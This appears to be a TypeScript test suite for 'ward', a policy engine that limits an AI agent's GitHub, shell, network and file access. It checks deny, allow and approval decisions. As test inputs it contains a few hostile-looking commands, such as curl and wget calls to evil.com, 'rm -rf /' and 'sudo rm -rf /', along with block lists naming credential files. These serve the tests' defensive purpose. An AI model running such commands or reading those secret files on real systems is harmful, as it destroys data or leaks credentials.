/**
 * Integration tests for the complete ward enforcement flow.
 *
 * These tests validate end-to-end scenarios from ward config → enforcement → decision,
 * covering the critical path that the agent runtime depends on.
 */
import { describe, it, expect } from "vitest";
import {
  enforceWard,
  canPerform,
  getApprovalPolicy,
  validateWard,
  type Ward,
} from "../index.js";

// ─── Scenario 1: David CTO ───────────────────────────────────────────────
// A CTO creates a ward for a code reviewer agent:
//   - GitHub read on `myorg/api` only
//   - Can add PR comments (requires approval)
//   - Can create branches matching `ai/*` pattern
//   - No shell access
//   - 30 min budget

function makeDavidCTOWard(): Ward {
  return {
    version: "1",
    workerId: "worker-david-review",
    capabilities: [
      {
        service: "github",
        actions: ["list_repos", "get_file", "list_branches", "create_branch", "add_comment"],
        constraints: {
          allowedRepos: ["myorg/api"],
          branchPattern: "^ai/.*",
          readOnlyRepos: [],
          maxFilesChanged: 20,
          prohibitedPaths: [".env*", "*.key"],
        },
      },
    ],
    shell: { enabled: false },
    filesystem: {
      root: "/workspace",
      readOnly: true,
      blockedPaths: [".env*", "*.pem", "*.key", ".git/config"],
    },
    approvalTriggers: [{ pattern: "github_add_comment", requireApproval: true }],
    network: { allowedDomains: ["api.github.com"], denyAll: true },
    budget: { maxMinutes: 30, alertAtPercent: 80 },
    durability: {
      checkpointIntervalMinutes: 15,
      recoveryStrategy: "resume",
      maxRetries: 3,
    },
    scheduling: {
      enabled: false,
      maxFollowUps: 10,
      maxDelayMinutes: 1440,
      minDelayMinutes: 5,
      allowAbsoluteTime: false,
    },
    createdAt: "2026-02-16T10:00:00.000Z",
    createdBy: "david-cto",
  };
}

describe("Scenario 1: David CTO — Code Review Agent", () => {
  const ward = makeDavidCTOWard();

  it("allows github_list_repos (no repo constraint on list)", () => {
    const result = enforceWard(ward, "github_list_repos", {});
    expect(result.action).toBe("allow");
  });

  it("allows github_get_file on myorg/api", () => {
    const result = enforceWard(ward, "github_get_file", {
      owner: "myorg",
      repo: "api",
      path: "src/index.ts",
    });
    expect(result.action).toBe("allow");
  });

  it("denies github_get_file on myorg/infrastructure (not in allowedRepos)", () => {
    const result = enforceWard(ward, "github_get_file", {
      owner: "myorg",
      repo: "infrastructure",
      path: "terraform/main.tf",
    });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("not in the allowed list");
  });

  it("denies github_get_file on evil/hack (not in allowedRepos)", () => {
    const result = enforceWard(ward, "github_get_file", {
      owner: "evil",
      repo: "hack",
      path: "exploit.py",
    });
    expect(result.action).toBe("deny");
  });

  it("allows github_create_branch with ai/* pattern", () => {
    const result = enforceWard(ward, "github_create_branch", {
      owner: "myorg",
      repo: "api",
      branchName: "ai/fix-123",
      fromSha: "abc123",
    });
    expect(result.action).toBe("allow");
  });

  it('denies github_create_branch with name "main" (violates branchPattern)', () => {
    const result = enforceWard(ward, "github_create_branch", {
      owner: "myorg",
      repo: "api",
      branchName: "main",
      fromSha: "abc123",
    });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("does not match required pattern");
  });

  it("requires approval for github_add_comment", () => {
    const result = enforceWard(ward, "github_add_comment", {
      owner: "myorg",
      repo: "api",
      issueNumber: 42,
      comment: "LGTM",
    });
    expect(result.action).toBe("require_approval");
    expect(result.reason).toContain("github_add_comment");
  });

  it("denies shell_exec (shell disabled)", () => {
    const result = enforceWard(ward, "shell_exec", { command: "ls" });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("Shell access is disabled");
  });

  it("denies when time budget is exceeded", () => {
    const result = enforceWard(
      ward,
      "github_list_repos",
      {},
      {
        currentMinutes: 31,
      },
    );
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("Time budget exceeded");
  });

  it("allows within budget", () => {
    const result = enforceWard(
      ward,
      "github_list_repos",
      {},
      {
        currentMinutes: 15,
      },
    );
    expect(result.action).toBe("allow");
  });

  it("denies github_create_pr (action not in allowed list)", () => {
    const result = enforceWard(ward, "github_create_pr", {
      owner: "myorg",
      repo: "api",
      title: "Sneaky PR",
      head: "ai/fix",
      base: "main",
    });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("not permitted");
  });

  it("denies slack_post_message (no slack capability)", () => {
    const result = enforceWard(ward, "slack_post_message", {
      channel: "#general",
      text: "Hello",
    });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("No capability configured");
  });

  it("denies reading .env files via github", () => {
    const result = enforceWard(ward, "github_get_file", {
      owner: "myorg",
      repo: "api",
      path: ".env.production",
    });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("prohibited pattern");
  });

  it("canPerform reflects capabilities correctly", () => {
    expect(canPerform(ward, "github", "list_repos")).toBe(true);
    expect(canPerform(ward, "github", "get_file", { owner: "myorg", repo: "api", path: "x" })).toBe(
      true,
    );
    expect(canPerform(ward, "github", "get_file", { owner: "evil", repo: "hack", path: "x" })).toBe(
      false,
    );
    expect(canPerform(ward, "github", "create_pr")).toBe(false);
    expect(canPerform(ward, "slack", "post_message")).toBe(false);
  });

  it("getApprovalPolicy reflects decisions correctly", () => {
    expect(getApprovalPolicy(ward, "github_list_repos", {})).toBe("auto_approve");
    expect(
      getApprovalPolicy(ward, "github_add_comment", {
        owner: "myorg",
        repo: "api",
        issueNumber: 1,
        comment: "x",
      }),
    ).toBe("require_approval");
    expect(getApprovalPolicy(ward, "slack_post_message", {})).toBe("deny");
  });
});

// ─── Scenario 2: Shell Ward Enforcement ──────────────────────────────────

describe("Scenario 2: Shell Ward Enforcement", () => {
  const ward: Ward = {
    version: "1",
    workerId: "worker-shell-test",
    capabilities: [
      {
        service: "github",
        actions: ["list_repos", "get_file"],
      },
    ],
    shell: {
      enabled: true,
      allowedCommands: [
        "^npm (test|run lint|run build|run typecheck)",
        "^(cat|head|tail|less|grep|find|ls|wc|tree)",
        "^git (log|diff|status|show|blame)",
        "^node -e",
      ],
      blockedCommands: ["rm\\s+-rf", "git\\s+push", "sudo", "chmod"],
    },
    filesystem: {
      root: "/workspace",
      readOnly: false,
      blockedPaths: [".env*", "*.pem", "*.key", ".git/config"],
    },
    approvalTriggers: [],
    network: { allowedDomains: ["api.github.com"], denyAll: true },
    budget: { maxMinutes: 60, alertAtPercent: 80 },
    durability: {
      checkpointIntervalMinutes: 15,
      recoveryStrategy: "resume",
      maxRetries: 3,
    },
    scheduling: {
      enabled: false,
      maxFollowUps: 10,
      maxDelayMinutes: 1440,
      minDelayMinutes: 5,
      allowAbsoluteTime: false,
    },
    createdAt: "2026-02-16T10:00:00.000Z",
    createdBy: "test-user",
  };

  it("allows npm test", () => {
    const result = enforceWard(ward, "shell_exec", { command: "npm test" });
    expect(result.action).toBe("allow");
  });

  it("allows npm run lint", () => {
    const result = enforceWard(ward, "shell_exec", { command: "npm run lint" });
    expect(result.action).toBe("allow");
  });

  it("allows git log", () => {
    const result = enforceWard(ward, "shell_exec", { command: "git log --oneline" });
    expect(result.action).toBe("allow");
  });

  it("allows ls", () => {
    const result = enforceWard(ward, "shell_exec", { command: "ls -la" });
    expect(result.action).toBe("allow");
  });

  it("denies rm -rf (blocked command)", () => {
    const result = enforceWard(ward, "shell_exec", { command: "rm -rf /" });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("blocked pattern");
  });

  it("denies git push (blocked command)", () => {
    const result = enforceWard(ward, "shell_exec", { command: "git push origin main" });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("blocked pattern");
  });

  it("denies sudo (blocked command)", () => {
    const result = enforceWard(ward, "shell_exec", { command: "sudo rm -rf /" });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("blocked pattern");
  });

  it("denies curl (not in allowedCommands)", () => {
    const result = enforceWard(ward, "shell_exec", { command: "curl https://evil.com" });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("does not match any allowed pattern");
  });

  it("denies wget (not in allowedCommands)", () => {
    const result = enforceWard(ward, "shell_exec", { command: "wget https://evil.com/payload" });
    expect(result.action).toBe("deny");
  });

  it("allows node -e (in allowedCommands, for analysis tools)", () => {
    const result = enforceWard(ward, "shell_exec", {
      command: "node -e \"console.log(JSON.parse(require('fs').readFileSync('package.json')))\"",
    });
    expect(result.action).toBe("allow");
  });

  it("blockedCommands takes priority over allowedCommands", () => {
    // chmod is blocked even though a pattern might be broad enough to match
    const result = enforceWard(ward, "shell_exec", { command: "chmod 777 /workspace/file" });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("blocked pattern");
  });
});

// ─── Scenario 3: Budget Enforcement ──────────────────────────────────────

describe("Scenario 3: Budget Enforcement", () => {
  const ward: Ward = {
    version: "1",
    workerId: "worker-budget-test",
    capabilities: [{ service: "github", actions: ["list_repos", "get_file"] }],
    shell: { enabled: true },
    filesystem: {
      root: "/workspace",
      readOnly: false,
      blockedPaths: [],
    },
    approvalTriggers: [],
    network: { allowedDomains: ["api.github.com"], denyAll: true },
    budget: { maxMinutes: 1, alertAtPercent: 50 },
    durability: {
      checkpointIntervalMinutes: 15,
      recoveryStrategy: "resume",
      maxRetries: 3,
    },
    scheduling: {
      enabled: false,
      maxFollowUps: 10,
      maxDelayMinutes: 1440,
      minDelayMinutes: 5,
      allowAbsoluteTime: false,
    },
    createdAt: "2026-02-16T10:00:00.000Z",
    createdBy: "test-user",
  };

  it("allows actions when well within budget", () => {
    const result = enforceWard(
      ward,
      "github_list_repos",
      {},
      {
        currentMinutes: 0.1,
      },
    );
    expect(result.action).toBe("allow");
  });

  it("denies when time budget is exhausted (at 100%)", () => {
    const result = enforceWard(
      ward,
      "github_list_repos",
      {},
      {
        currentMinutes: 1.0,
      },
    );
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("Time budget exceeded");
    if (result.action === "deny") {
      expect(result.violation.rule).toBe("budget.maxMinutes");
    }
  });

  it("denies when time budget is exceeded (above 100%)", () => {
    const result = enforceWard(
      ward,
      "github_list_repos",
      {},
      {
        currentMinutes: 2.0,
      },
    );
    expect(result.action).toBe("deny");
  });

  it("budget check runs before capability checks", () => {
    // Even an action for an unknown service gets budget-denied first
    const result = enforceWard(
      ward,
      "slack_post_message",
      {},
      {
        currentMinutes: 5.0,
      },
    );
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("Time budget exceeded");
  });

  it("budget check runs before shell checks", () => {
    const result = enforceWard(
      ward,
      "shell_exec",
      { command: "ls" },
      {
        currentMinutes: 5.0,
      },
    );
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("Time budget exceeded");
  });

  it("allows actions without context (no budget tracking)", () => {
    // No context means no budget check — useful for first call
    const result = enforceWard(ward, "github_list_repos", {});
    expect(result.action).toBe("allow");
  });

  it("handles missing budget limits gracefully", () => {
    const noBudgetWard: Ward = {
      ...ward,
      budget: { alertAtPercent: 80 },
    };
    const result = enforceWard(
      noBudgetWard,
      "github_list_repos",
      {},
      {
        currentCostUsd: 1000,
        currentMinutes: 1000,
      },
    );
    // No limits set, so no budget enforcement
    expect(result.action).toBe("allow");
  });
});

// ─── Scenario 4: Approval Policy ─────────────────────────────────────────

describe("Scenario 4: Approval Policy", () => {
  const ward: Ward = {
    version: "1",
    workerId: "worker-approval-test",
    capabilities: [
      {
        service: "github",
        actions: ["list_repos", "get_file", "create_pr", "add_comment", "create_branch"],
        constraints: {
          allowedRepos: ["myorg/api"],
          branchPattern: "^ai/.*",
        },
      },
    ],
    shell: {
      enabled: true,
      allowedCommands: ["^npm test", "^ls"],
    },
    filesystem: {
      root: "/workspace",
      readOnly: false,
      blockedPaths: [".env*"],
    },
    approvalTriggers: [
      { pattern: "github_create_pr", requireApproval: true },
      { pattern: "*_delete_*", requireApproval: true },
      { pattern: "shell:rm *", requireApproval: true },
    ],
    network: { allowedDomains: ["api.github.com"], denyAll: true },
    budget: { maxMinutes: 120, alertAtPercent: 80 },
    durability: {
      checkpointIntervalMinutes: 15,
      recoveryStrategy: "resume",
      maxRetries: 3,
    },
    scheduling: {
      enabled: false,
      maxFollowUps: 10,
      maxDelayMinutes: 1440,
      minDelayMinutes: 5,
      allowAbsoluteTime: false,
    },
    createdAt: "2026-02-16T10:00:00.000Z",
    createdBy: "test-user",
  };

  it("requires approval for github_create_pr", () => {
    const result = enforceWard(ward, "github_create_pr", {
      owner: "myorg",
      repo: "api",
      title: "Add feature",
      head: "ai/feature-1",
      base: "main",
    });
    expect(result.action).toBe("require_approval");
    if (result.action === "require_approval") {
      expect(result.details.trigger).toBe("github_create_pr");
      expect(result.details.toolName).toBe("github_create_pr");
    }
  });

  it("allows github_get_file without approval", () => {
    const result = enforceWard(ward, "github_get_file", {
      owner: "myorg",
      repo: "api",
      path: "README.md",
    });
    expect(result.action).toBe("allow");
  });

  it("allows github_list_repos without approval", () => {
    const result = enforceWard(ward, "github_list_repos", {});
    expect(result.action).toBe("allow");
  });

  it("requires approval for wildcard delete pattern", () => {
    const wardWithDelete: Ward = {
      ...ward,
      capabilities: [
        {
          service: "github",
          actions: ["delete_branch"],
          constraints: { allowedRepos: ["myorg/api"] },
        },
      ],
    };
    const result = enforceWard(wardWithDelete, "github_delete_branch", {
      owner: "myorg",
      repo: "api",
    });
    expect(result.action).toBe("require_approval");
    if (result.action === "require_approval") {
      expect(result.details.trigger).toBe("*_delete_*");
    }
  });

  it("requires approval for shell rm commands", () => {
    // The shell:rm pattern matches shell commands starting with rm
    // But first, the shell must pass allowedCommands check
    // Since allowedCommands only allows npm test and ls, rm won't pass allowedCommands
    // So it gets denied by shell policy before reaching approval triggers
    const wardWithRm: Ward = {
      ...ward,
      shell: {
        enabled: true,
        allowedCommands: ["^npm test", "^ls", "^rm"],
      },
    };
    const result = enforceWard(wardWithRm, "shell_exec", { command: "rm old-file.txt" });
    expect(result.action).toBe("require_approval");
    if (result.action === "require_approval") {
      expect(result.details.trigger).toBe("shell:rm *");
    }
  });

  it("denial takes priority over approval (unauthorized repo)", () => {
    // Even though github_create_pr would normally require approval,
    // if the repo is not allowed, it's denied outright
    const result = enforceWard(ward, "github_create_pr", {
      owner: "evil",
      repo: "hack",
      title: "Malicious PR",
      head: "main",
      base: "main",
    });
    expect(result.action).toBe("deny");
  });

  it("approval trigger with requireApproval: false acts as allow", () => {
    const wardWithOptionalApproval: Ward = {
      ...ward,
      approvalTriggers: [{ pattern: "github_create_pr", requireApproval: false }],
    };
    const result = enforceWard(wardWithOptionalApproval, "github_create_pr", {
      owner: "myorg",
      repo: "api",
      title: "PR",
      head: "ai/x",
      base: "main",
    });
    expect(result.action).toBe("allow");
  });

  it("getApprovalPolicy maps decisions correctly", () => {
    expect(getApprovalPolicy(ward, "github_list_repos", {})).toBe("auto_approve");
    expect(
      getApprovalPolicy(ward, "github_create_pr", {
        owner: "myorg",
        repo: "api",
        title: "x",
        head: "ai/x",
        base: "main",
      }),
    ).toBe("require_approval");
    expect(getApprovalPolicy(ward, "slack_post_message", {})).toBe("deny");
  });
});

// ─── Scenario 5: Ward Validation ─────────────────────────────────────────

describe("Scenario 5: Ward Validation", () => {
  it("accepts a fully valid ward config", () => {
    const result = validateWard({
      version: "1",
      workerId: "w-1",
      capabilities: [{ service: "github", actions: ["list_repos"] }],
      shell: { enabled: false },
      filesystem: { root: "/workspace" },
      approvalTriggers: [],
      network: { allowedDomains: ["api.github.com"] },
      budget: {},
      durability: {},
      createdAt: "2026-02-16T00:00:00.000Z",
      createdBy: "test",
    });
    expect(result.success).toBe(true);
    expect(result.data).toBeDefined();
    expect(result.errors).toBeUndefined();
  });

  it("rejects a config with invalid version", () => {
    const result = validateWard({
      version: "99",
      workerId: "w-1",
      capabilities: [],
      shell: { enabled: false },
      filesystem: { root: "/workspace" },
      approvalTriggers: [],
      network: { allowedDomains: [] },
      budget: {},
      durability: {},
      createdAt: "2026-02-16T00:00:00.000Z",
      createdBy: "test",
    });
    expect(result.success).toBe(false);
    expect(result.errors).toBeDefined();
    const versionErr = result.errors!.find((e) => e.path === "version");
    expect(versionErr).toBeDefined();
  });

  it("rejects empty object with multiple field-level errors", () => {
    const result = validateWard({});
    expect(result.success).toBe(false);
    expect(result.errors!.length).toBeGreaterThan(3);
    // Should have errors for version, capabilities, shell, filesystem, etc. (workerId is optional)
    const paths = result.errors!.map((e) => e.path);
    expect(paths).toContain("version");
  });

  it("rejects invalid datetime in createdAt", () => {
    const result = validateWard({
      version: "1",
      workerId: "w-1",
      capabilities: [],
      shell: { enabled: false },
      filesystem: { root: "/workspace" },
      approvalTriggers: [],
      network: { allowedDomains: [] },
      budget: {},
      durability: {},
      createdAt: "not-a-date",
      createdBy: "test",
    });
    expect(result.success).toBe(false);
    const dateErr = result.errors!.find((e) => e.path === "createdAt");
    expect(dateErr).toBeDefined();
  });

  it("applies defaults for optional fields", () => {
    const result = validateWard({
      version: "1",
      workerId: "w-1",
      capabilities: [],
      shell: { enabled: false },
      filesystem: { root: "/workspace" },
      approvalTriggers: [],
      network: { allowedDomains: [] },
      budget: {},
      durability: {},
      createdAt: "2026-02-16T00:00:00.000Z",
      createdBy: "test",
    });
    expect(result.success).toBe(true);
    if (result.success) {
      expect(result.data!.budget.alertAtPercent).toBe(80);
      expect(result.data!.network.denyAll).toBe(true);
      expect(result.data!.filesystem.readOnly).toBe(false);
      expect(result.data!.filesystem.blockedPaths).toEqual([
        ".env*",
        "*.pem",
        "*.key",
        ".git/config",
        ".git/hooks/**",
        ".gitconfig",
        ".bashrc",
        ".bash_profile",
        ".profile",
        ".npmrc",
        ".yarnrc",
        ".npmrc.yml",
      ]);
      expect(result.data!.durability.checkpointIntervalMinutes).toBe(15);
      expect(result.data!.durability.recoveryStrategy).toBe("resume");
      expect(result.data!.durability.maxRetries).toBe(3);
    }
  });

  it("builds and validates a code-reviewer policy from fixture", () => {
    const ward: Ward = {
      version: "1",
      workerId: "w-cr",
      createdBy: "user-1",
      capabilities: [{ service: "github", actions: ["list_repos", "get_file", "get_pr", "add_comment"] }],
      shell: { enabled: false },
      filesystem: { root: "/workspace", readOnly: true, blockedPaths: [".env*", "*.pem", "*.key"] },
      approvalTriggers: [{ pattern: "github_add_comment", requireApproval: true }],
      network: { allowedDomains: ["api.github.com"], denyAll: true },
      budget: { maxMinutes: 30, alertAtPercent: 80 },
      durability: { checkpointIntervalMinutes: 15, recoveryStrategy: "resume", maxRetries: 3 },
      scheduling: {
        enabled: false,
        maxFollowUps: 5,
        maxDelayMinutes: 60,
        minDelayMinutes: 5,
        allowAbsoluteTime: false,
      },
    };
    const result = validateWard(ward);
    expect(result.success).toBe(true);
    expect(result.data!.workerId).toBe("w-cr");
    expect(result.data!.createdBy).toBe("user-1");
    expect(result.data!.shell.enabled).toBe(false);
  });

  it("fixture code-reviewer ward enforces correctly", () => {
    const ward: Ward = {
      version: "1",
      workerId: "w-test",
      createdBy: "u-test",
      capabilities: [{ service: "github", actions: ["list_repos", "get_file", "get_pr", "add_comment"] }],
      shell: { enabled: false },
      filesystem: { root: "/workspace", readOnly: true, blockedPaths: [".env*", "*.pem", "*.key"] },
      approvalTriggers: [{ pattern: "github_add_comment", requireApproval: true }],
      network: { allowedDomains: ["api.github.com"], denyAll: true },
      budget: { maxMinutes: 30, alertAtPercent: 80 },
      durability: { checkpointIntervalMinutes: 15, recoveryStrategy: "resume", maxRetries: 3 },
      scheduling: {
        enabled: false,
        maxFollowUps: 5,
        maxDelayMinutes: 60,
        minDelayMinutes: 5,
        allowAbsoluteTime: false,
      },
    };

    // Shell disabled for code reviewer
    expect(enforceWard(ward, "shell_exec", { command: "ls" }).action).toBe("deny");

    // GitHub get_file should work (no repo constraints set yet)
    expect(
      enforceWard(ward, "github_get_file", {
        owner: "any",
        repo: "repo",
        path: "README.md",
      }).action,
    ).toBe("allow");

    // Comments require approval
    expect(
      enforceWard(ward, "github_add_comment", {
        owner: "any",
        repo: "repo",
        issueNumber: 1,
        comment: "Looks good!",
      }).action,
    ).toBe("require_approval");
  });
});

// ─── Cross-cutting: Decision ordering ────────────────────────────────────

describe("Cross-cutting: enforcement decision ordering", () => {
  const ward: Ward = {
    version: "1",
    workerId: "w-order",
    capabilities: [
      {
        service: "github",
        actions: ["create_pr"],
        constraints: { allowedRepos: ["myorg/api"] },
      },
    ],
    shell: { enabled: true },
    filesystem: {
      root: "/workspace",
      readOnly: false,
      blockedPaths: [],
    },
    approvalTriggers: [{ pattern: "github_create_pr", requireApproval: true }],
    network: { allowedDomains: ["api.github.com"], denyAll: true },
    budget: { maxMinutes: 1, alertAtPercent: 50 },
    durability: {
      checkpointIntervalMinutes: 15,
      recoveryStrategy: "resume",
      maxRetries: 3,
    },
    scheduling: {
      enabled: false,
      maxFollowUps: 10,
      maxDelayMinutes: 1440,
      minDelayMinutes: 5,
      allowAbsoluteTime: false,
    },
    createdAt: "2026-02-16T00:00:00.000Z",
    createdBy: "test",
  };

  it("budget denial takes priority over everything", () => {
    const result = enforceWard(
      ward,
      "github_create_pr",
      {
        owner: "myorg",
        repo: "api",
      },
      { currentMinutes: 5.0 },
    );
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("Time budget exceeded");
  });

  it("constraint denial takes priority over approval trigger", () => {
    const result = enforceWard(ward, "github_create_pr", {
      owner: "evil",
      repo: "hack",
    });
    expect(result.action).toBe("deny");
    expect(result.reason).toContain("not in the allowed list");
  });

  it("approval trigger fires when constraints pass", () => {
    const result = enforceWard(ward, "github_create_pr", {
      owner: "myorg",
      repo: "api",
    });
    expect(result.action).toBe("require_approval");
  });

  it("decision results carry structured data", () => {
    // Deny decision has violation details
    const deny = enforceWard(ward, "slack_post_message", {});
    expect(deny.action).toBe("deny");
    if (deny.action === "deny") {
      expect(deny.violation).toBeDefined();
      expect(deny.violation.rule).toBeDefined();
      expect(deny.violation.detail).toBeDefined();
    }

    // Approval decision has trigger details
    const approval = enforceWard(ward, "github_create_pr", {
      owner: "myorg",
      repo: "api",
    });
    expect(approval.action).toBe("require_approval");
    if (approval.action === "require_approval") {
      expect(approval.details).toBeDefined();
      expect(approval.details.trigger).toBe("github_create_pr");
      expect(approval.details.toolName).toBe("github_create_pr");
    }

    // Allow decision has reason
    const allow = enforceWard(ward, "shell_exec", { command: "echo hello" });
    expect(allow.action).toBe("allow");
    expect(allow.reason).toBeDefined();
  });
});

// ─── Cross-cutting: Multi-connector ward ─────────────────────────────────

describe("Cross-cutting: multi-connector ward", () => {
  const ward: Ward = {
    version: "1",
    workerId: "w-multi",
    capabilities: [
      {
        service: "github",
        actions: ["list_repos", "get_file"],
        constraints: { allowedRepos: ["myorg/api"] },
      },
      {
        service: "gmail",
        actions: ["read_email", "search"],
      },
    ],
    shell: { enabled: false },
    filesystem: {
      root: "/workspace",
      readOnly: true,
      blockedPaths: [],
    },
    approvalTriggers: [],
    network: { allowedDomains: ["api.github.com", "gmail.googleapis.com"], denyAll: true },
    budget: { alertAtPercent: 80 },
    durability: {
      checkpointIntervalMinutes: 15,
      recoveryStrategy: "resume",
      maxRetries: 3,
    },
    scheduling: {
      enabled: false,
      maxFollowUps: 10,
      maxDelayMinutes: 1440,
      minDelayMinutes: 5,
      allowAbsoluteTime: false,
    },
    createdAt: "2026-02-16T00:00:00.000Z",
    createdBy: "test",
  };

  it("allows github actions within constraints", () => {
    expect(
      enforceWard(ward, "github_get_file", { owner: "myorg", repo: "api", path: "x" }).action,
    ).toBe("allow");
  });

  it("denies github actions outside constraints", () => {
    expect(
      enforceWard(ward, "github_get_file", { owner: "evil", repo: "x", path: "x" }).action,
    ).toBe("deny");
  });

  it("allows gmail actions (no constraints validator registered)", () => {
    // Gmail has no registered constraint validator, so constraints pass by default
    expect(enforceWard(ward, "gmail_read_email", {}).action).toBe("allow");
    expect(enforceWard(ward, "gmail_search", {}).action).toBe("allow");
  });

  it("denies gmail actions not in the list", () => {
    expect(enforceWard(ward, "gmail_send_email", {}).action).toBe("deny");
  });

  it("denies slack (no capability)", () => {
    expect(enforceWard(ward, "slack_post_message", {}).action).toBe("deny");
  });

  it("denies shell (disabled)", () => {
    expect(enforceWard(ward, "shell_exec", { command: "ls" }).action).toBe("deny");
  });
});
